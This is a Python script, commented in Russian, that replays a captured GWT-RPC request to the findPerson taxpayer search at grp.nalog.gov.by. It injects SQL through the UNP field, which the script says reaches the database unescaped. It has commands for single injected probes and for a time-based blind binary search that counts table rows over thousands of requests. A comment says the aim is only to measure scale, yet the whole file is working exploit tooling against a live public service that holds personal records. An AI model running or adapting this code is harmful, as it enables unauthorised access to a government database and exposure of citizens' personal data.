"""Клиент GWT-RPC для findPerson (F-14) и оценка масштаба выборки.

Кадр запроса снят из живого приложения (HAR) и повторяется без изменений,
кроме значений полей DTO. Позиции в кадре:

  ...|by.sws.grp.shared.dto.Search/...|java.lang.Integer/...||<ФИО>|<УНП>|1|2|...

Поле УНП — 14-е значение DTO — уходит в SQL без экранирования, поэтому
подстановка меняет запрос сервера.

Модули:
    python3 rpc.py frame                 — показать шаблон кадра
    python3 rpc.py probe "<значение>"    — один запрос, показать ответ
    python3 rpc.py count "<expr>" "<hi>" — двоичный поиск числа строк
"""
import http.client
import json
import os
import re
import ssl
import sys
import threading
import time
import urllib.parse

HOST = 'grp.nalog.gov.by'
URL = '/findPerson/dispatch/SearchDataAction'
MODULE_BASE = 'https://grp.nalog.gov.by/findPerson/grp/'
PERMUTATION = '8EB5FF38A433B0913150A236DA46CF15'

# Шаблон кадра: значения полей DTO подставляются по позиции.
FRAME_HEAD = ('7|0|12|https://grp.nalog.gov.by/findPerson/grp/|'
              'F0AD1B3A20CB65C087DE86B174D018FB|'
              'com.gwtplatform.dispatch.rpc.shared.DispatchService|execute|'
              'java.lang.String/2004016611|'
              'com.gwtplatform.dispatch.rpc.shared.Action|'
              'by.sws.grp.shared.dispatch.SearchDataAction/1193007121|'
              'by.sws.grp.shared.dto.Search/2407663385|'
              'java.lang.Integer/3438268394||')
FRAME_TAIL = '|1|2|3|4|2|5|6|0|7|8|0|0|9|1|10|11|10|12|0|'

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')

# Раскладка значений DTO Search снята из живого приложения (перехват XHR):
#   слот 1 — идентификационный номер, слот 2 — ФИО, слот 3 — УНП или № документа.
# Режим поиска задаётся двумя числами в хвосте:
#   mode=10 — поиск по УНП, mode=12 — поиск по ФИО + реквизиту документа;
#   doctype=12 — реквизит «идентификационный номер», doctype=10 — «№ документа».
FRAME_HEAD_V = FRAME_HEAD[:-1]
FRAME_TAIL_V = '|1|2|3|4|2|5|6|0|7|8|0|0|9|1|10|11|%d|%d|0|'


def build_frame(fio='', unp=''):
    """Кадр GWT-RPC с подставленными ФИО и УНП."""
    return FRAME_HEAD + fio + '|' + unp + FRAME_TAIL


def build_frame_v(ident='', fio='', unp='', doc='', mode=10, doctype=12):
    """Кадр с выбором варианта поиска.

    mode=10, doctype=12 — УНП + ФИО (режим по умолчанию);
    mode=12, doctype=12 — идентификационный номер + ФИО;
    mode=12, doctype=10 — № документа + ФИО.
    """
    third = doc if doctype == 10 else unp
    return FRAME_HEAD_V + ident + '|' + fio + '|' + third + FRAME_TAIL_V % (mode, doctype)


def request(frame, timeout=20):
    """Отправляет кадр и возвращает (статус, тело, секунды)."""
    ctx = ssl.create_default_context()
    conn = http.client.HTTPSConnection(HOST, timeout=timeout, context=ctx)
    body = frame.encode('utf-8')
    headers = {
        'Content-Type': 'text/x-gwt-rpc; charset=UTF-8',
        'X-GWT-Module-Base': MODULE_BASE,
        'X-GWT-Permutation': PERMUTATION,
        'User-Agent': UA,
        'Referer': 'https://grp.nalog.gov.by/findPerson/',
        'Origin': 'https://grp.nalog.gov.by',
        'Content-Length': str(len(body)),
    }
    t0 = time.time()
    conn.request('POST', URL, body=body, headers=headers)
    resp = conn.getresponse()
    data = resp.read()
    elapsed = time.time() - t0
    conn.close()
    return resp.status, data, elapsed


_SESSION = threading.local()


def session_request(frame, timeout=20, encoding='utf-8'):
    """То же, но соединение переиспользуется внутри потока.

    Рукопожатие TLS стоит заметно дороже самого запроса, а перебор проб
    делает тысячи запросов подряд. Соединение на поток убирает эту цену из
    цикла; протухшее соединение переоткрывается автоматически.

    encoding — кодировка тела запроса. По умолчанию utf-8. Значение 'cp1251'
    нужно для кириллических литералов: база однобайтовая, и SQL-текст должен
    нести байт cp1251, а не UTF-8 (иначе литерал не совпадёт с данными).
    """
    conn = getattr(_SESSION, 'conn', None)
    if conn is None:
        ctx = ssl.create_default_context()
        conn = http.client.HTTPSConnection(HOST, timeout=timeout, context=ctx)
        _SESSION.conn = conn
    body = frame.encode(encoding)
    headers = {
        'Content-Type': 'text/x-gwt-rpc; charset=UTF-8',
        'X-GWT-Module-Base': MODULE_BASE,
        'X-GWT-Permutation': PERMUTATION,
        'User-Agent': UA,
        'Referer': 'https://grp.nalog.gov.by/findPerson/',
        'Origin': 'https://grp.nalog.gov.by',
        'Content-Length': str(len(body)),
    }
    t0 = time.time()
    try:
        conn.request('POST', URL, body=body, headers=headers)
        resp = conn.getresponse()
        data = resp.read()
    except Exception:
        try:
            conn.close()
        except Exception:  # noqa: BLE001 — соединение уже мертво
            pass
        _SESSION.conn = None
        raise
    return resp.status, data, time.time() - t0


def decode(data):
    return data.decode('utf-8', 'replace')


def summarise(text):
    """Короткая сводка по ответу: есть ли запись, исключение или данные."""
    if 'ActionException' in text:
        m = re.search(r'message="([^"]*)"', text)
        return {'kind': 'exception', 'message': m.group(1) if m else text[:200],
                'len': len(text)}
    if '//OK[' in text:
        return {'kind': 'ok', 'len': len(text), 'head': text[:300]}
    return {'kind': 'other', 'len': len(text), 'head': text[:300]}


def cmd_probe(value):
    frame = build_frame('Тест Тест Тест', value)
    st, data, elapsed = request(frame)
    text = decode(data)
    info = summarise(text)
    print('статус=%s  %.2fs  байт=%d' % (st, elapsed, len(data)))
    print('сводка:', json.dumps(info, ensure_ascii=False)[:600])
    print('ответ:', text[:800])
    return info


def cmd_count(expr, hi_max):
    """Двоичный поиск по числу строк: предикат (expr)>=mid.

    Истинное условие отвечает заметно дольше (полный проход по таблице),
    ложное — сразу с исключением. Оценка числа строк нужна, чтобы
    измерить масштаб выборки, а не чтобы выгружать данные.
    """
    lo, hi = 0, hi_max
    probes = 0
    while lo < hi:
        mid = (lo + hi + 1) // 2
        frame = build_frame('Тест Тест Тест', expr % mid)
        st, data, elapsed = request(frame)
        text = decode(data)
        probes += 1
        truthy = ('//OK[' in text) and elapsed > 0.9
        if truthy:
            lo = mid
        else:
            hi = mid - 1
        print('  mid=%-10d %.2fs %s → %d' % (mid, elapsed, 'истина' if truthy else 'ложь', lo),
              flush=True)
    print('итог: %d (проб: %d)' % (lo, probes))
    return lo


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return
    cmd = sys.argv[1]
    if cmd == 'frame':
        print(build_frame('ФИО', 'УНП'))
    elif cmd == 'probe':
        cmd_probe(sys.argv[2] if len(sys.argv) > 2 else '111111111')
    elif cmd == 'count':
        expr = sys.argv[2]
        hi = int(sys.argv[3]) if len(sys.argv) > 3 else 1 << 24
        cmd_count(expr, hi)
    elif cmd == 'v':
        ident = sys.argv[2] if len(sys.argv) > 2 else ''
        fio = sys.argv[3] if len(sys.argv) > 3 else 'Тест Тест Тест'
        mode = int(sys.argv[4]) if len(sys.argv) > 4 else 12
        doctype = int(sys.argv[5]) if len(sys.argv) > 5 else 12
        frame = build_frame_v(ident=ident, fio=fio, mode=mode, doctype=doctype)
        st, data, elapsed = request(frame)
        text = decode(data)
        print('режим=%d типреквизита=%d  длина_идентификатора=%d' % (mode, doctype, len(ident)))
        print('статус=%s  %.2fs  байт=%d' % (st, elapsed, len(data)))
        print('сводка:', json.dumps(summarise(text), ensure_ascii=False)[:600])
        print('ответ:', text[:800])
    else:
        print(__doc__)


if __name__ == '__main__':
    main()
